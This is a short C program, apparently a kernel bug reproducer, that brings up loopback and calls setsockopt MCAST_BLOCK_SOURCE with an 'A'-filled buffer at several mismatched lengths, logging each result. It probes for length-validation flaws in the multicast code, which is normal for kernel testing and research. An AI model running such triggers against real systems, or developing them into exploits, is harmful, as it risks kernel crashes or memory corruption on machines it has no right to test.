#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/mount.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <net/if.h>
#include <netinet/in.h>
int main(void){
 mkdir("/proc",0755); mount("proc","/proc","proc",0,NULL);
 int s=socket(AF_INET,SOCK_DGRAM,0);
 struct ifreq ifr; memset(&ifr,0,sizeof ifr); strcpy(ifr.ifr_name,"lo");
 ifr.ifr_flags=IFF_UP|IFF_RUNNING|IFF_LOOPBACK|IFF_MULTICAST;
 printf("[mc3] setflags=%d\n",ioctl(s,SIOCSIFFLAGS,&ifr));
 unsigned char b[0x108]; memset(b,0x41,sizeof b);
 *(unsigned short*)(b+0)=AF_INET; *(unsigned short*)(b+0x10)=AF_INET;
 *(int*)(b+0x20)=1;
 int lens[3]={0x28,0x108,0x24}; const char*nm[3]={"40","264","36"};
 for(int i=0;i<3;i++){
   errno=0; int r=setsockopt(s,IPPROTO_IP,MCAST_BLOCK_SOURCE,b,lens[i]);
   printf("[mc3] BLOCK_SOURCE len=%s ret=%d errno=%d\n",nm[i],r,errno);
 }
 printf("[mc3] DONE\n"); sync(); while(1)sleep(3600);
}
